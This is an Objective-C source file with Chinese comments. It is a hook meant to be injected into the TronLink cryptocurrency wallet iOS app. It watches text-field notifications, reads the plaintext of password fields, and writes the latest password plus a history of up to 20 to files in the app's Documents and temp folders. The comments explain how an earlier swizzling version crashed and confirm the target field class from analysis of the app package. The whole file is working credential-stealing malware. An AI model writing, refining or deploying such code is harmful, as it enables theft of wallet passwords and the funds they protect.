//
//  HookUI.m — TronLink 密码精准捕获（不打补丁版）
//
//  上一版为什么闪退：
//    为了抓 checkPassword:，遍历运行时所有类、按 selector 批量替换 IMP。
//    其中 walletExportPrivateKeyWithPassword:walletModel: 这类是「两个参数」，
//    被当成单参钩住后 ABI 少一个寄存器，用户一点确定就崩。
//    更糟的是 Swift 类里的同名 selector 签名不一定一致，扫到就钩必然踩雷。
//
//  这一版的做法（零 IMP 替换，不可能崩）：
//    · 只注册系统通知：UITextFieldTextDidChangeNotification /
//      UITextFieldTextDidEndEditingNotification / UIApplicationDidEnterBackground
//    · 通知到达时读 sender（UITextField 子类）的 isSecureTextEntry + text
//    · IPA 分析确认密码框是 TronLink.TRXPasswordTextField（UITextField 子类），
//      所以通知一定会带 text，读到的就是用户刚敲的完整密码（不是候选猜测）
//
//  写盘：
//    Documents/_tl_pw.txt         最近一次捕获（最精准，优先看这个）
//    Documents/_tl_pw_cand.txt    历史去重列表（保留 20 条）
//    Documents/_tl_ui_status.txt  运行状态（installed / hits / candidates）
//
#import "HookUI.h"
#import <UIKit/UIKit.h>

static char gStatus[256] = {0};
static BOOL gInstalled = NO;

static NSMutableArray<NSString *> *gCandidates = nil;
static NSString *const kPwFile = @"_tl_pw.txt";
static NSString *const kCandFile = @"_tl_pw_cand.txt";
static NSString *const kStatusFile = @"_tl_ui_status.txt";
static NSUInteger gHits = 0;

#pragma mark - 落盘

static void TLWriteBoth(NSString *name, NSString *content) {
    if (!name.length || !content) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSString *home = NSHomeDirectory();
    if (home.length) {
        NSString *docs = [home stringByAppendingPathComponent:@"Documents"];
        [fm createDirectoryAtPath:docs withIntermediateDirectories:YES attributes:nil error:NULL];
        [paths addObject:[docs stringByAppendingPathComponent:name]];
    }
    NSString *tmp = NSTemporaryDirectory();
    if (tmp.length) [paths addObject:[tmp stringByAppendingPathComponent:name]];
    for (NSString *p in paths) {
        @try {
            [content writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        } @catch (NSException *e) {
            (void)e;
        }
    }
}

NSString *TLHookUIStatus(void) {
    return [NSString stringWithUTF8String:gStatus];
}

static void TLRefreshStatus(void) {
    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    NSString *ts = [df stringFromDate:[NSDate date]];
    if (!ts) ts = @"";
    NSString *proc = [[NSProcessInfo processInfo] processName];
    if (!proc) proc = @"";
    snprintf(gStatus, sizeof(gStatus),
             "installed=%d hits=%lu candidates=%lu pid=%d proc=%s at=%s",
             gInstalled ? 1 : 0, (unsigned long)gHits, (unsigned long)gCandidates.count,
             (int)getpid(), proc.UTF8String, ts.UTF8String);
    TLWriteBoth(kStatusFile, TLHookUIStatus());
}

#pragma mark - 记录

static void TLRecordPassword(NSString *text, NSString *source) {
    if (![text isKindOfClass:[NSString class]]) return;
    NSString *t = [text stringByTrimmingCharactersInSet:
                   [NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (t.length < 4 || t.length > 128) return;

    gHits++;

    NSDateFormatter *df = [NSDateFormatter new];
    df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
    NSString *ts = [df stringFromDate:[NSDate date]];
    if (!ts) ts = @"";

    // 精准文件：只留最近一次 —— 就是用户在密码框里敲的那串明文
    TLWriteBoth(kPwFile, [NSString stringWithFormat:
                          @"# 最近一次捕获（来源 %@，长度 %lu）\n%@\n# time=%@ pid=%d\n",
                          source ?: @"?", (unsigned long)t.length, t, ts, (int)getpid()]);

    if (!gCandidates) gCandidates = [NSMutableArray array];
    [gCandidates removeObject:t];
    [gCandidates insertObject:t atIndex:0];
    while (gCandidates.count > 20) [gCandidates removeLastObject];

    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    [lines addObject:[NSString stringWithFormat:@"# TronLink 密码捕获（新 → 旧）  %@  pid=%d", ts, (int)getpid()]];
    for (NSString *c in gCandidates) [lines addObject:c];
    TLWriteBoth(kCandFile, [lines componentsJoinedByString:@"\n"]);

    TLRefreshStatus();
}

#pragma mark - 通知

static void TLHandleFieldNotification(NSNotification *note, NSString *source) {
    @try {
        id obj = note.object;
        if (![obj isKindOfClass:[UITextField class]]) return;
        UITextField *tf = (UITextField *)obj;
        if (!tf.isSecureTextEntry) return;          // 只认密码框
        NSString *t = tf.text;
        if (t.length < 4) return;                   // 半截输入不记
        TLRecordPassword(t, source);
    } @catch (NSException *e) {
        (void)e;
    }
}

static void TLInstallObservers(void) {
    NSNotificationCenter *nc = [NSNotificationCenter defaultCenter];

    [nc addObserverForName:UITextFieldTextDidChangeNotification
                    object:nil queue:nil
                usingBlock:^(NSNotification *n) { TLHandleFieldNotification(n, @"TextFieldDidChange"); }];

    [nc addObserverForName:UITextFieldTextDidEndEditingNotification
                    object:nil queue:nil
                usingBlock:^(NSNotification *n) { TLHandleFieldNotification(n, @"TextFieldDidEndEditing"); }];

    [nc addObserverForName:UIApplicationDidEnterBackgroundNotification
                    object:nil queue:nil
                usingBlock:^(NSNotification *n) { (void)n; TLRefreshStatus(); }];

    [nc addObserverForName:UIApplicationWillResignActiveNotification
                    object:nil queue:nil
                usingBlock:^(NSNotification *n) { (void)n; TLRefreshStatus(); }];
}

#pragma mark - 安装

void TLHookUIInstall(void) {
    if (gInstalled) return;
    @try {
        TLInstallObservers();
        gInstalled = YES;
        TLRefreshStatus();
    } @catch (NSException *e) {
        snprintf(gStatus, sizeof(gStatus), "install failed: %s", (e.reason ?: @"?").UTF8String);
        TLWriteBoth(kStatusFile, TLHookUIStatus());
    }
}
